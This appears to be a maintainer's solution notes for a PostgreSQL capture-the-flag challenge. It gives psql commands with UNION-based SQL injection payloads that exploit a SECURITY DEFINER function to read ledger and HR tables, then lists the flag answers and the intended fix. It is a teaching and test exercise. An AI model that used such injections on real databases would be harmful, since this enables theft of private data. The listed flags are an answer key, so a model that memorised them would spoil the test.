# Maintainer notes

## Solution

``` bash
psql -w -h 127.0.0.1 -U website -d shop -At -c "SELECT * FROM sales.find_order('x'' UNION SELECT note FROM accounting.ledger --')"
psql -w -h 127.0.0.1 -U website -d shop -At -c "SELECT * FROM sales.find_order('x'' UNION SELECT note FROM hr.notes --')"
psql -w -h 127.0.0.1 -U website -d shop -c "\df+ sales.find_order"
```

-   `ledger-code`: `HACKIN{8b2673cf011ff29ef771f9520d8c81f1}` in `accounting.ledger`.
-   `staff-tag`: `HACKIN{d12cf21a9c031335e745022b7cec113d}` in `hr.notes`.
-   `lookup-review`: `HACKIN{ae75f10ec19e1d5462d51cc72935a29a}` in the comment of `sales.find_order`.

The function is `SECURITY DEFINER`, so the injected query runs with the rights of its owner.

## Security note

The codes and notes are made up. The database listens only on 127.0.0.1 in the
container, with a read-only root filesystem, no capabilities, and no network route.
The seed file is part of the image, as in `sql-injection`. The defensive partner
`advanced-postgresql-row-security-001` covers the repair: `format` with `%I` and `%L`,
or a query without dynamic text, and no more rights than the caller needs.
